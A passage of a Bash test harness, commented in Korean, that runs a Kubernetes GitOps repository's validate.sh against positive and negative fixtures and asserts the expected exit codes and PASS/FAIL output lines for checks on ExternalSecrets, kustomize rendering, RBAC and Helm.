#!/usr/bin/env bash
# =============================================================================
# tests/validate.tests.sh — tests/validate.sh 자기검사 (T033)
#
# tests/fixtures/<case>/ 마다 validate.sh를 --root 로 돌려 기대 exit 코드와 메시지(있어야/없어야)를 단언한다.
#   - positive/            : 계약을 만족하는 최소 완전 트리 → exit 0
#   - 그 밖의 디렉터리      : 검사 항목별 부정 픽스처(각 항목이 실제로 FAIL 코드를 내는 최소 예시) → exit 1 + 코드
#                            ⚠ 부분 트리 픽스처의 exit 1은 판정 근거가 아니다 — 무관한 검사(5.x 등)도 FAIL하므로 결함이 없어도 1이다.
#                            근거는 그 하위 검사에 고유한 `+[FAIL] <코드> — …` 단언과, 그룹 PASS 줄이 없다는 `-[PASS] <코드>` 음성 단언이다
#   - author/*.diff        : 검사 6(봇 작성자) 입력 — positive 트리 위에서 환경변수로 넘긴다
#   - tests/.tmp/          : (T047) 검사 6의 SHA 경로 케이스가 쓰는 임시 git 저장소(mergebase · lines · submodule · textconv)와
#                            git 밖 디렉터리(nogit), 도구 없는 PATH의 심 디렉터리, 검사 12.4·12.5의 임시 트리(helm-src-* — 이름이
#                            charts인 디렉터리는 .gitignore 대상이라 커밋되는 픽스처로 만들 수 없다. 원본은 fixtures/helm-src/tree/),
#                            검사 13의 저장소 루트 케이스(rbac-root-* — 임시 트리의 tests/에 validate.sh 사본을 넣어 그 트리를 저장소 루트로
#                            돌린다: 완전성 판정은 --root가 스크립트의 저장소 루트일 때만 돈다), 검사 12.4의 저장소 루트 케이스(helm-src-root-no-argocd
#                            — 같은 방식), 검사 11.3·11.4의 심볼릭 링크 케이스(fmt-dirsource-link — 링크는 커밋하지 않는다. 원본은 fixtures/fmt/link/.
#                            링크를 만들 수 없는 환경에서는 이유를 적은 [SKIP]으로 건너뜀에 센다 — CI · 판정용 실행에서는 실패), 검사 11.5의
#                            심볼릭 링크 케이스(fmt-symlink · fmt-symlink-nogit — 같은 방식. 원본은 fixtures/fmt/symlink/)와 인덱스 케이스의 임시
#                            git 저장소(fmt-symlink-index — 작업 트리에는 일반 파일 · 인덱스에만 모드 120000),
#                            (T075) 검사 3.9 · 7.1 · 7.5 · 11.6 · 11.7 · 13.7 · 14의 임시 트리(케이스 이름 = 설계 D9 표의 부정 픽스처 이름 · GP-1 리뷰 재현 — positive의 앱 부분
#                            사본에 변이 하나: JSON6902 패치 · yq -i · 파일 하나. 커밋되는 픽스처 디렉터리를 72개 더 두지 않는다 — 아래 「T075」 절),
#                            검사 1 「네트워크 없는 렌더」의 kustomize 심 디렉터리(nonet-bin — build마다 차단 env를 찍고 실패한다)와
#                            승인 관문 classify의 자기 시험 저장소(classify-* — .github/workflows/validate.yml의 스텝 classify `run:` 글자를 yq로 꺼내
#                            임시 git 저장소에서 그대로 돌린다), (T080) 검사 15의 표식 사본(validate.ak-<조합>.sh)과 15.0 받기 함수 하네스(ak-tgz-* —
#                            validate.sh의 함수를 글자 그대로 떼어 만든 드라이버 · 가짜 curl 심 · 시나리오 디렉터리 — 아래 「검사 15 AK」 절),
#                            (T098) 검사 17의 렌더 사본 + 변이 트리(mon/<사례> — fixtures/mon-render/ok 사본 · 저장소 루트 사례는 tests/에 validate.sh 사본 ·
#                            helm 사례는 실제 platform/monitoring 사본)와 기록값 사본(validate.mon-pins.sh — 아래 「검사 17 MON」 절).
#                            --root는 저장소 안이어야 하므로 여기에 만든다(.gitignore 대상). 시작할 때와 끝날 때(EXIT trap) 통째로 지운다
# 실제 트리 검사(validate.sh 기본 실행)는 tests/ 를 제외하므로 픽스처가 실제 결과에 섞이지 않는다.
#
# 도구가 없으면 VALIDATE_SKIP_TOOLS=1로 내려가 실행한다(어떤 검사가 SKIP되는지 출력). yq(mikefarah)가 없으면
# 대부분의 단언이 성립할 수 없으므로 즉시 실패한다(fail-closed). VALIDATE_TESTS_REQUIRE_TOOLS=1 또는 CI=true 이면
# 도구 누락 시 SKIP 모드로 내려가지 않고 exit 1 (CI에서 조용히 불완전한 결과가 통과하지 않도록). 이 두 스위치에서는
# helm도 필수다(T047) — 없으면 helm이 필요한 케이스(rel-scoped 4개 등)가 "도구 없음" 단언으로 바뀌어 통과하기 때문이다.
# 스위치가 없는 로컬 실행에서 helm이 없을 때의 동작은 그대로다(그 케이스만 "도구 없음" 단언).
# 각 케이스는 env -u 로 작성자·발신자·모드 관련 환경변수를 지우고 시작한다(CI의 GITHUB_EVENT_NAME, PR_SENDER, VALIDATE_ONLY_AUTHOR 등이 새지 않도록 —
# VALIDATE_ONLY_AUTHOR가 새면 모든 케이스가 검사 6만 돌게 된다).
#
# 부분 실행: VALIDATE_TESTS_ONLY='<bash 확장 정규식>'이면 이름이 맞는 케이스만 돌리고 나머지는 건너뛴다(건너뛴 수를 센다 —
#   준비 블록을 통째로 건너뛸 때도 skip_cases로 세므로, 어떤 필터든 건너뜀 + 실행 = 전체 케이스 수).
#   요약 줄이 "부분 실행 — 필터 '…' · 건너뜀 N"을 드러내고, 맞는 케이스가 0개면 exit 1이다(빈 실행을 통과로 읽지 않는다).
#   예: VALIDATE_TESTS_ONLY='^(positive|app-source-)' bash tests/validate.tests.sh
#   ⚠ 부분 실행은 반복 작업용이다 — PR·과제 마무리 판정은 필터 없는 전체 실행으로 한다(tests/README.md). 비어 있으면 필터 없음.
# =============================================================================
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd -P)"
VALIDATE="$HERE/validate.sh"
FIX="$HERE/fixtures"
# 임시 git 저장소·심 디렉터리(머리 주석 「tests/.tmp/」). 지난 실행이 실패로 남긴 것을 지우고 시작하고, 어떻게 끝나든 지운다
TMP="$HERE/.tmp"
# TMP는 이 스크립트의 셸 변수다 — 환경에 TMP가 이미 내보내져 있으면(Windows) 위 대입이 자식 프로세스의 TMP까지 바꿔, Go 도구(kustomize의 helm
#   인플레이트)가 아직 없는 tests/.tmp에 임시 디렉터리를 만들려다 렌더가 실패한다(2026-09-30 실측 — rel-scoped의 helm 케이스). 내보내지 않는다
#   (Linux는 Go가 TMPDIR을 보므로 영향이 없었다 — 환경에 TMP가 없으면 이 줄은 아무것도 하지 않는다).
export -n TMP
rm -rf -- "$TMP"
trap 'rm -rf -- "$TMP"' EXIT

missing=()
for t in yq kustomize kubeconform gitleaks; do
  if command -v "$t" >/dev/null 2>&1; then
    if [[ $t == yq ]] && ! yq --version 2>/dev/null | grep -q mikefarah; then missing+=("yq(mikefarah 아님)"); fi
  else
    missing+=("$t")
  fi
done
# helm은 CI·판정용 실행(아래 두 스위치)에서만 필수다(머리 주석). 로컬에서 없으면 helm 케이스가 "도구 없음" 단언으로 바뀐다
if [[ ${VALIDATE_TESTS_REQUIRE_TOOLS:-0} == 1 || ${CI:-} == true ]] && ! command -v helm >/dev/null 2>&1; then
  missing+=(helm)
fi
if [[ ${#missing[@]} -gt 0 ]]; then
  if [[ ${VALIDATE_TESTS_REQUIRE_TOOLS:-0} == 1 || ${CI:-} == true ]]; then
    printf '도구 없음: %s — VALIDATE_TESTS_REQUIRE_TOOLS=1/CI=true 이므로 SKIP 모드로 내려가지 않고 실패한다(exit 1)\n' "${missing[*]}"
    exit 1
  fi
  printf '도구 없음: %s → VALIDATE_SKIP_TOOLS=1 로 실행(해당 검사는 SKIP, 결과는 CI 기준으로 불완전)\n' "${missing[*]}"
  export VALIDATE_SKIP_TOOLS=1
  for m in "${missing[@]}"; do
    if [[ $m == yq* ]]; then printf 'yq(mikefarah)가 없으면 자기검사를 수행할 수 없다 — 설치 후 다시 실행\n'; exit 1; fi
  done
fi

N=0; NF=0
FAILED=()

# 부분 실행 필터(머리 주석 「부분 실행」). 정규식이 틀리면 조용히 0건이 되지 않도록 먼저 거른다([[ =~ ]]는 2를 돌려준다).
ONLY=${VALIDATE_TESTS_ONLY:-}
NSKIP=0
if [[ -n $ONLY ]]; then
  # 부분 실행은 반복 작업용이다. CI와 판정용 실행(도구 누락 규칙과 같은 두 스위치)에서는 부분 실행의 exit 0이 "전체 통과"로
  # 읽히지 않도록 아예 실행하지 않는다(2026-09-28 범위 한정 검증 DV-4).
  if [[ ${VALIDATE_TESTS_REQUIRE_TOOLS:-0} == 1 || ${CI:-} == true ]]; then
    printf "VALIDATE_TESTS_ONLY='%s' — VALIDATE_TESTS_REQUIRE_TOOLS=1/CI=true 에서는 부분 실행을 허용하지 않는다(exit 1)\n" "$ONLY"
    exit 1
  fi
  only_rc=0
  [[ '' =~ $ONLY ]] || only_rc=$?
  if [[ $only_rc == 2 ]]; then
    printf "VALIDATE_TESTS_ONLY='%s'는 bash 확장 정규식이 아니다 — 실행하지 않는다(exit 1)\n" "$ONLY"
    exit 1
  fi
fi
# selected <케이스 이름> — 필터가 없거나 이름이 맞으면 0. 아니면 건너뜀을 세고 1
selected() {
  if [[ -z $ONLY ]] || [[ $1 =~ $ONLY ]]; then return 0; fi
  NSKIP=$((NSKIP + 1))
  return 1
}
# any_selected <케이스 이름>... — 하나라도 필터에 맞으면 0. 건너뜀을 세지 않는다(준비 작업 — 임시 저장소 등 — 을 할지 정할 때만 쓴다)
any_selected() {
  local c
  for c in "$@"; do
    if [[ -z $ONLY ]] || [[ $c =~ $ONLY ]]; then return 0; fi
  done
  return 1
}
# skip_cases <케이스 이름>... — any_selected가 거짓이라 블록을 통째로 건너뛸 때 그 케이스들을 건너뜀으로 센다
#   (어떤 필터를 주든 건너뜀 + 실행 = 전체 케이스 수가 되게). 필터에 맞는 이름이 섞여 있으면 그 이름은 세지 않으므로
#   any_selected의 else 쪽에서만 부른다
skip_cases() {
  local c
  for c in "$@"; do selected "$c" || true; done
}
# fail_case <이름> <사유> — 준비 단계가 실패해 validate를 돌리지 못한 케이스를 FAIL로 센다(조용히 빠지지 않게)
fail_case() {
  selected "$1" || return 0
  N=$((N + 1)); NF=$((NF + 1)); FAILED+=("$1")
  printf '[FAIL] %s\n       - 준비 실패: %s\n' "$1" "$2"
}

# run_case <이름> <root> <기대 exit> [--env K=V]... [--arg <validate.sh 인자>]... [--script <경로>] [+있어야 할 문자열 | -있으면 안 되는 문자열]...
#   --arg 는 --root 뒤에 차례로 붙는다(예: --arg --author-id --arg 323873425)
#   --script 는 validate.sh 대신 돌릴 사본(검사 13의 저장소 루트 케이스 — 임시 트리의 tests/validate.sh. 기본은 이 디렉터리의 validate.sh)
run_case() {
  selected "$1" || return 0
  local name=$1 root=$2 want=$3; shift 3
  local -a envs=() args=() asserts=() cwd_args=()
  local script=$VALIDATE
  while [[ $# -gt 0 ]]; do
    case "$1" in
      --env) envs+=("$2"); shift 2 ;;
      --arg) args+=("$2"); shift 2 ;;
      --script) script=$2; shift 2 ;;
      --cwd) cwd_args=(-C "$2"); shift 2 ;;
      *) asserts+=("$1"); shift ;;
    esac
  done
  local out rc=0 ok=1 a
  # 봇 목록(VALIDATE_BOT_AUTHORS·VALIDATE_BOT_IDS)도 지운다 — 작성자 단언은 스크립트 기본값을 전제로 한다.
  # 이벤트 발신자(PR_SENDER·PR_SENDER_ID)도 지운다 — CI 러너의 값이 새면 발신자 판정 케이스가 흔들린다
  out=$(env -u GITHUB_EVENT_NAME -u VALIDATE_REQUIRE_AUTHOR -u PR_AUTHOR -u PR_AUTHOR_ID -u PR_SENDER -u PR_SENDER_ID \
        -u CHANGED_FILES -u CHANGED_DIFF \
        -u VALIDATE_BASE_SHA -u VALIDATE_HEAD_SHA -u VALIDATE_ONLY_AUTHOR -u VALIDATE_BOT_AUTHORS -u VALIDATE_BOT_IDS \
        "${cwd_args[@]}" "${envs[@]}" bash "$script" --root "$root" "${args[@]}" 2>&1) || rc=$?
  N=$((N + 1))
  local problems=()
  if [[ $rc != "$want" ]]; then ok=0; problems+=("exit $rc ≠ 기대 $want"); fi
  for a in "${asserts[@]}"; do
    case "$a" in
      +*) [[ $out == *"${a:1}"* ]] || { ok=0; problems+=("없음: ${a:1}"); } ;;
      -*) [[ $out != *"${a:1}"* ]] || { ok=0; problems+=("있으면 안 됨: ${a:1}"); } ;;
    esac
  done
  if [[ $ok == 1 ]]; then
    printf '[PASS] %s\n' "$name"
  else
    NF=$((NF + 1)); FAILED+=("$name")
    printf '[FAIL] %s\n' "$name"
    local p; for p in "${problems[@]}"; do printf '       - %s\n' "$p"; done
    printf '       --- validate.sh 출력(FAIL/WARN/SKIP 줄) ---\n'
    printf '%s\n' "$out" | grep -E '^\[(FAIL|WARN|SKIP)\]|^error' | sed 's/^/       | /' || true
  fi
  # 첫 케이스(positive)의 SKIP 줄은 투명성을 위해 보여준다
  if [[ $name == positive ]]; then
    printf '%s\n' "$out" | grep -E '^\[SKIP\]' | sed 's/^/       /' || true
  fi
}

DIGEST_FILE='apps/identity-admin/overlays/dev/kustomization.yaml'

# 도구 의존 검사의 PASS 단언은 도구가 있을 때만(없으면 SKIP이 정답)
positive_asserts=('+[PASS] 2 APP-SSA' '+[PASS] 3 ES' '+[PASS] 3.5 ES-⑤⑥' '+[PASS] 4a IMG-newTag'
  # 3.8 CNPG-retain(T054): 긍정 트리에는 postgresql.cnpg.io Database·DatabaseRole이 없다 — 대상 0의 안정 어구만(yq만 필요 · kustomize 유무와 무관)
  '+[PASS] 3.8 CNPG-retain — postgresql.cnpg.io Database·DatabaseRole 대상 0개(파일+렌더링) — 대상 없음'
  # 4a IMG-entry(T047 G4c): overlays/dev · overlays/prod의 images 항목 각 1개(name + newName + digest)
  '+[PASS] 4a IMG-entry — kustomization images 2개 항목(kustomization 2개): 항목마다 name(문자열)·digest 있음 · 키 ⊆ {name, newName, digest}'
  '+[PASS] 5.1 POL-ns' '+[PASS] 5.2 POL-set' '+[PASS] 5.3 POL-egress' '+[PASS] 5.4 POL-port' '+[PASS] 5.5 POL-limitrange'
  '+[PASS] 5.6 POL-webhook-src'
  '+[PASS] 6 AUTHOR' '+[PASS] 7.1 WAVE' '+[PASS] 7.2 WAVE-dir' '+[PASS] 7.3 WAVE-secrets-base'
  '+[PASS] 7.4 APP-source — Application 25개(파일+렌더링) spec.source 키 = {path, repoURL, targetRevision}'
  '+[PASS] 9.1 CSS-set' '+[PASS] 9.2 CSS-auth' '+[PASS] 9.3 CSS-k8s' '+[PASS] 9.4 CSS-conditions'
  # 검사 11 · 12(T047): directory source 경로는 root가 읽는 clusters/oci-k3s/apps 하나(Application 24 = 앱 2 + 플랫폼 22) · helmCharts 없음
  #   (T059) 플랫폼 22번째 platform-tests의 source.path platform/policies/tests는 이 부분 트리에 없다 → 11.3 "트리에 없음 1"
  #   (T075) Application은 파일 하나에 문서 하나다(validate 14.0) — 11.4의 YAML 파일 수 = 문서 수 = 24
  '+[PASS] 11.1 FMT-list' '+[PASS] 11.2 FMT-appset'
  '+[PASS] 11.3 FMT-dirsource — directory source 경로 1개(clusters/oci-k3s/apps) — .json·.jsonnet·.libsonnet 파일·하위 디렉터리 없음 · Application source.path 25개 = directory source 1 · kustomization 23 · 트리에 없음 1'
  '+[PASS] 11.4 FMT-dirsource-kind — directory source 경로 1개의 YAML 파일 24개 · 문서 24개 모두 Application(argoproj.io/…) · 빈 문서 0개 건너뜀'
  # 11.5: 링크 0 — 항목 수는 단언하지 않는다(인덱스 항목 수는 픽스처가 커밋됐는지에 따라 로컬과 CI가 다르다)
  '+[PASS] 11.5 FMT-symlink — 심볼릭 링크 0개 — 작업 트리 항목 '
  '+[PASS] 12.1 HELM-repo' '+[PASS] 12.2 HELM-version' '+[PASS] 12.3 HELM-legacy'
  '+[PASS] 12.4 HELM-argocd — helmCharts를 쓰는 kustomization 0개 — 대상 없음' '+[PASS] 12.5 HELM-chartsdir'
  # 7.5 · 14.8(T075): yq만 쓴다 — platform/argocd는 자리표시 · apps/** kustomization 셋(base · overlays dev · prod)의 경로 항목 12개(base 8 · dev 1 · prod 3)
  '+[PASS] 7.5 WAVE-argocd-placeholder — platform/argocd/kustomization.yaml = 자리표시(최상위 키 {apiVersion, kind, resources} · resources [])'
  #   (T075 보정 2026-11-18 — 재검토 G1A-8) helmCharts · secretGenerator 0은 apps/** 범위의 말이다 · tests 범위는 최상위 키 집합으로 본다 ·
  #   (마지막 재검토 G1B-6) tests 범위 항목은 같은 디렉터리의 파일뿐이다
  '+[PASS] 14.8 APP-remote — kustomization 3개(apps/** 3 · platform/policies/tests/** 0) · 경로 항목 12개: 원격 ref 0 · apps/** 경로 가둠(overlay = 같은 디렉터리 파일 + ../../base · base = 같은 디렉터리 파일) · apps/** helmCharts · secretGenerator 0 · 모두 저장소 안 실재 경로 · 인라인 generator · transformer · validator 0(인라인 전략 병합 패치 0개는 경로 아님) · platform/policies/tests/** 최상위 키 ⊆ {apiVersion, kind, namespace, resources} · 항목 = 같은 디렉터리의 파일(resources[] 문자열)'
  # 11.6 · 11.7 · 14.9(T075 보정 2026-11-18 — yq만 · 11.6은 도구 없이): 모든 kustomization의 최상위 키 = 정본 철자 · 경로를 받는 구조체 항목의
  #   직속 키 = 정본 철자(파일 · 키 수는 단언하지 않는다 — 픽스처가 늘면 바뀐다) · clusters/oci-k3s/apps 바로 아래 = *.yaml 24개뿐 · 앱 kustomization 셋
  #   (base 1 · overlay 2)의 키 = 계약 집합(모든 깊이 — 재검토 G1B-4)
  '+[PASS] 11.7 FMT-kust-keys — kustomization 파일 '
  '+· 병합 키 · 태그 0 · 중첩(경로를 받는 구조체 항목 '
  '+[PASS] 11.6 FMT-dirsource-files — clusters/oci-k3s/apps 바로 아래 항목 24개 = *.yaml · *.yml 24개 · README.md 0개 — kustomization 파일 · 다른 확장자 · 하위 디렉터리 0'
  '+[PASS] 14.9 APP-kust-keys — 앱 kustomization 3개(base 1 · overlay 2): base 키 = {apiVersion, kind, resources} · overlay 키 ⊆ {apiVersion, kind, namespace, resources, images, patches} · 모든 깊이: resources[] 문자열 · images[] 키 ⊆ {name, newName, digest} · patches[] 키 ⊆ {target, patch} · patches[].target 키 ⊆ {group, version, kind, name, namespace, labelSelector, annotationSelector} · 그 밖 자리의 맵 · 목록 0'
  '+결과: PASS' '-[FAIL]')
if command -v kustomize >/dev/null 2>&1 && command -v kubeconform >/dev/null 2>&1; then
  # 5.6 PASS 줄의 소스 수는 kustomize 유무로 갈린다(SKIP 모드에서는 "렌더 0" — 한계 절 참조)
  # ES 수: `secrets/<ns>`의 ES는 파일 · 자기 디렉터리 렌더 · 배달자 렌더로 3번 세어진다 —
  # 배달자에 ns를 하나 더하면 +3이다(T045 G4에서 두 번째 ns를 더해 23 → 26).
  positive_asserts+=('+[PASS] 1 KUST' '+[PASS] 1b KUST-plain' '+ExternalSecret 26개(파일+렌더링)'
    # 검사 1(T053): CRD 파생 스키마 줄은 안정 어구만 단언한다 — 긍정 트리는 CRD 0개("CRD 0개 → 스키마 파일 0개")라 수는 단언하지 않는다
    '+CRD 스키마 파생:'
    '+webhook 정책을 담은 소스: 원본 1 · 렌더 1'
    # 검사 10(T046): 긍정 트리의 platform/reloader는 순수 매니페스트라 helm 없이 렌더된다(kustomize만 필요).
    '+[PASS] 10 REL — platform/reloader (rendered): ClusterRole·ClusterRoleBinding 0 · Deployment reloader/reloader args = ["--log-level=info","--namespaces=identity,jt-dev,jt-prod,reloader","--reload-strategy=annotations"] · kind {ServiceAccount 1 · Deployment 1 · Role 5 · RoleBinding 5}(합계 12) · Role·RoleBinding ns 집합 = {identity,jt-dev,jt-prod,reloader} · RoleBinding → 같은 ns의 Role · 주체 = ServiceAccount reloader/reloader · reloader-role 규칙 동일·와일드카드 없음 · Reloader 이미지 컨테이너 1개(containers.0 · command 없음)'
    # 검사 13(T047 G4b): 긍정 트리의 RBAC는 platform/reloader의 Role 5 · RoleBinding 5뿐이다(기준선 밖의 것 없음 · 부분 트리라 완전성은 보지 않는다)
    #   (T075) 렌더 28 = clusters/oci-k3s/projects(AppProject dev · prod — 13.7 통과 갈래)가 더해졌다
    '+[PASS] 13 RBAC — 렌더 28개 합산(부분 트리 — 기준선 밖의 것만 본다) — Role 5 · ClusterRole 0 · 바인딩 5장(RoleBinding 5 · ClusterRoleBinding 0) · 주체 5개 모두 이름을 다 적은 ServiceAccount · 토큰 발급 규칙을 가진 역할 0개(없음) · 렌더되지 않은 ClusterRole을 가리키는 바인딩 0장(없음) · Role을 가리키는 RoleBinding 5장 모두 같은 ns의 렌더된 Role · 내장 역할 이름의 ClusterRole 0 · aggregationRule 0 · aggregate-to-* 라벨 ClusterRole 0개(없음) · Reloader 주체(ServiceAccount reloader/reloader) 바인딩은 platform/reloader 렌더에만 — 그 렌더 안 5장(장수·모양은 검사 10)'
    # 3.9 · 13.7 · 14.0–14.7(T075 · 계약 §validate.yml 3 · 4 「(T075 보정 2026-11-17)」): 앱 부분은 모노레포 deploy/base 9파일 바이트 사본 + overlays dev · prod
    #   (렌더 객체 dev 8 · prod 10 — admin Ingress · Middleware는 prod만) + Application 파일 둘. ES: 원본 2(base) · 렌더 6(base · dev · prod 각 2) — overlay 렌더 4.
    #   AppProject: clusters/oci-k3s/projects 렌더 2 + 원본 2(이 트리의 bootstrap/argocd는 resources: []). 14.5 객체 39 = 원본 13(base 9 · dev 1 · prod 3) + 렌더 26.
    '+[PASS] 3.9 ES-app — apps/** ExternalSecret 8개(원본 2 · 렌더 6): dataFrom · templateFrom 없음 · target.template 있음 · mergePolicy Merge 아님 · refreshInterval 5m · refreshPolicy Periodic · creationPolicy Owner · overlay 렌더 ExternalSecret 4개 = pod 표(이름 · store · data[] · 항목 키 · template = base)'
    '+[PASS] 13.7 RBAC-appproject — AppProject 4개(렌더 2 · 원본 2) 모두 clusters/oci-k3s/projects · bootstrap/argocd에만 · 렌더의 dev/prod 2개 = 계약 꼴(허용 목록 8종 · 금지 ⊇ 6종 · destination 하나 · clusterResourceWhitelist [])'
    '+[PASS] 14.0 APP-app — clusters/oci-k3s/apps 파일 24개: 문서 하나 · kind Application · metadata.name = 파일 이름 — 앱 Application 2개: 계약 꼴(namespace argocd · finalizer · project = env · destination · spec 키 · syncPolicy) · source.path 렌더 2개의 객체 18개 ns = jt-<env> · cluster 범위 0'
    '+[PASS] 14.1 APP-env — overlay 렌더 2개 · pod 템플릿 객체 6개 · 컨테이너 10개: 금지 env 0 · 렌더 밖 ConfigMap·Secret 참조 0 · <pod>-migrate 참조는 PreSync Job <pod>-migrate 안에만 · envFrom · env[] = pod 표'
    '+[PASS] 14.2 APP-cm — overlay 렌더 2개 중 pod 템플릿 객체 있음 2개: ConfigMap <pod>-config 하나 · 키 집합 = pod 표 · 값 꼴(PLACEHOLDER- 0 · ENV · ALLOWED_HOSTS · KAFKA_USERNAME · ACCESS_*) · 대상 없음 0개(대상 0)'
    '+[PASS] 14.3 APP-ingress — overlay 렌더 2개 · Ingress 3개(m2m 2 · admin 1) · Middleware 1개 = pod 표(이름 · class · entrypoints · tls · backend · host · 경로 · stripPrefix)'
    '+[PASS] 14.4 APP-values — overlay 렌더 2개 중 pod 템플릿 객체 있음 2개: ConfigMap 값 = pod 표(env별) · 면제 상한 · dev ≠ prod 1쌍 · 대상 없음 0개(대상 0)'
    '+[PASS] 14.5 APP-hook — apps/** · platform/policies/tests/** 객체 39개(원본 13 · 렌더 26): helm.sh/hook 0 · argocd hook = PreSync뿐 — ExternalSecret · Job <pod>-migrate 8개'
    '+[PASS] 14.6 APP-image — overlay 렌더 2개 · 컨테이너 10개 모두 ghcr.io/joshua92y/<pod>@sha256:<64 hex>'
    '+[PASS] 14.7 APP-kinds — overlay 렌더 2개 · 객체 18개 모두 AppProject dev/prod 허용 목록 8종 · Secret 0 · Service 2개 ClusterIP(externalIPs · loadBalancerIP · nodePort 0)')
else
  positive_asserts+=('+webhook 정책을 담은 소스: 원본 1 · 렌더 0')
fi
if command -v gitleaks >/dev/null 2>&1; then
  positive_asserts+=('+[PASS] 8 LEAK')
fi

# --- 긍정 ---------------------------------------------------------------------
run_case positive "$FIX/positive" 0 "${positive_asserts[@]}"

# --- 1b: kustomization 밖 매니페스트 스키마 오류(kubeconform 없으면 SKIP이 정답) ----------
kust_plain_asserts=()
if command -v kubeconform >/dev/null 2>&1; then
  kust_plain_asserts+=('+[FAIL] 1b KUST-plain — kubeconform 실패: clusters/oci-k3s/apps/bad-app.yaml')
else
  kust_plain_asserts+=('+[SKIP] 1b KUST-plain — 도구 없음(kubeconform)')
fi
run_case kust-plain "$FIX/kust-plain" 1 "${kust_plain_asserts[@]}"

# --- 1: CRD 스키마 = 저장소 렌더 CRD 파생 1순위 · datreeio 폴백(T053 · 계약 §validate.yml 1 — 2026-10-13 개정) ----------------------
#   datreeio의 barmancloud.cnpg.io/objectstore_v1.json(2025-06-17 사본)은 data.compression lz4를 거부하지만 라이브 차트(plugin-barman-cloud 0.7.1 =
#   appVersion v0.14.0)의 CRD는 허용한다 — 검사 1은 렌더에 나온 CustomResourceDefinition의 spec.versions[].schema.openAPIV3Schema를 저장소 밖 임시
#   디렉터리(validate-crd-schemas.*)에 파생해 kubeconform -schema-location의 datreeio 앞에 둔다(validate.sh KC_ARGS · derive_crd_schemas).
#   crd-schema-repo-first : 렌더에 최소 ObjectStore CRD(enum에 lz4) + ObjectStore lz4 → 1 KUST PASS(datreeio만 보던 코드는 FAIL — 2026-10-13 실측 = red)
#   crd-schema-reject     : 같은 CRD + ObjectStore zstd(enum 밖) → 1 KUST FAIL · 메시지의 enum에 lz4가 있고 스키마 경로가 validate-crd-schemas.* 다
#                           (= 파생 스키마가 적용됐다는 증명 — datreeio 메시지의 enum에는 lz4가 없고 경로는 raw.githubusercontent.com/datreeio/… 다)
#   둘 다 부분 트리라 exit 1(다른 검사의 FAIL은 판정 근거가 아니다 — 머리 주석). 파생 줄은 안정 어구(`CRD 스키마 파생:`)만 단언한다 — 수는 트리마다 다르다.
crd_schema_repo_first_asserts=(); crd_schema_reject_asserts=()
if command -v kustomize >/dev/null 2>&1 && command -v kubeconform >/dev/null 2>&1; then
  crd_schema_repo_first_asserts+=('+[PASS] 1 KUST' '-[FAIL] 1 KUST' '+CRD 스키마 파생:')
  crd_schema_reject_asserts+=('+[FAIL] 1 KUST — kubeconform 실패: platform/barman-crd'
    "+'bzip2', 'gzip', 'lz4', 'snappy'" '+validate-crd-schemas.' '-[PASS] 1 KUST' '+CRD 스키마 파생:')
elif command -v kustomize >/dev/null 2>&1; then
  crd_schema_repo_first_asserts+=('+[SKIP] 1 KUST — 도구 없음(kubeconform)')
  crd_schema_reject_asserts+=('+[SKIP] 1 KUST — 도구 없음(kubeconform)')
else
  crd_schema_repo_first_asserts+=('+[SKIP] 1 KUST — 도구 없음(kustomize)')
  crd_schema_reject_asserts+=('+[SKIP] 1 KUST — 도구 없음(kustomize)')
fi
run_case crd-schema-repo-first "$FIX/crd-schema/repo-first" 1 "${crd_schema_repo_first_asserts[@]}"
run_case crd-schema-reject "$FIX/crd-schema/reject" 1 "${crd_schema_reject_asserts[@]}"

# --- ExternalSecret 규약 보강(3.0) · ①–⑦ ---------------------------------------
run_case es-0-conventions "$FIX/es-0-conventions" 1 \
  "+[FAIL] 3.0 ES-apiVersion — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-apiversion: apiVersion=external-secrets.io/v1beta1" \
  "+[FAIL] 3.0 ES-store — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-storekind: secretStoreRef.kind=SecretStore" \
  "+[FAIL] 3.0 ES-store — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-unknown-store: 알 수 없는 store 'vault-all'" \
  "+[FAIL] 3.0 ES-dataFrom — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-datafrom-find: dataFrom은 extract.key만 허용" \
  "+[FAIL] 3.0 ES-sourceRef — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-data-sourceref: data[]/dataFrom[].sourceRef" \
  "+[FAIL] 3.0 ES-sourceRef — apps/identity-admin/base/externalsecrets.yaml ExternalSecret/-/es-datafrom-sourceref: data[]/dataFrom[].sourceRef"
run_case es-1-key-regex "$FIX/es-1-key-regex" 1 \
  "+[FAIL] 3.1 ES-① — apps/identity-admin/base/externalsecret.yaml ExternalSecret/jt-dev/identity-admin-env: remoteRef.key 'dev/DB/Identity Admin'" \
  "+remoteRef.key 'secret/data/dev/db/identity_admin' 정규식 위반"
run_case es-2-scope-location "$FIX/es-2-scope-location" 1 \
  "+[FAIL] 3.2 ES-② — apps/identity-admin/overlays/dev/externalsecret.yaml ExternalSecret/jt-dev/identity-admin-env: 위치 'apps/identity-admin/overlays/dev/externalsecret.yaml'는 store vault-dev 이어야 함(현재 vault-prod)" \
  "+key 'prod/db/identity_admin/app'는 'dev/' 접두여야 함" \
  "+[FAIL] 3.2 ES-② — secrets/vault/externalsecret.yaml ExternalSecret/vault/vault-backup-oci: 위치 'secrets/vault/externalsecret.yaml'의 key 'dev/oci/backup-credentials'는 'platform/' 접두여야 함"
# (T098 G-PR1) secrets/** 위치의 store · key 접두 — `secrets/monitoring/` Grafana Cloud 자격(ns monitoring · 키 7). 위 es-2는 secrets/** 쪽에서
#   key 접두만 고정하고 store 불일치는 overlays/dev로만 본다(secrets/** 위치에서만 store 판정을 건너뛰는 변이는 이 케이스 전에 어느 케이스에도
#   걸리지 않았다) — 실제 ES에서 store 하나만 바꾼 문서(store 줄)와 remoteRef.key에 `kv/`를 붙인 문서(3.1 정규식 + 3.2 접두 줄)로 두 갈래를
#   secrets/** 위치에서 고정한다. 음성: store를 바꾼 문서에는 접두 줄이 없고(키는 전부 platform/) · kv 접두 문서에는 store 줄이 없으며(store는
#   맞다) · 3.0(apiVersion · store 이름)은 걸리지 않고 · 그룹 PASS 줄이 없다
run_case es-2-secrets-store "$FIX/es-2-secrets-store" 1 \
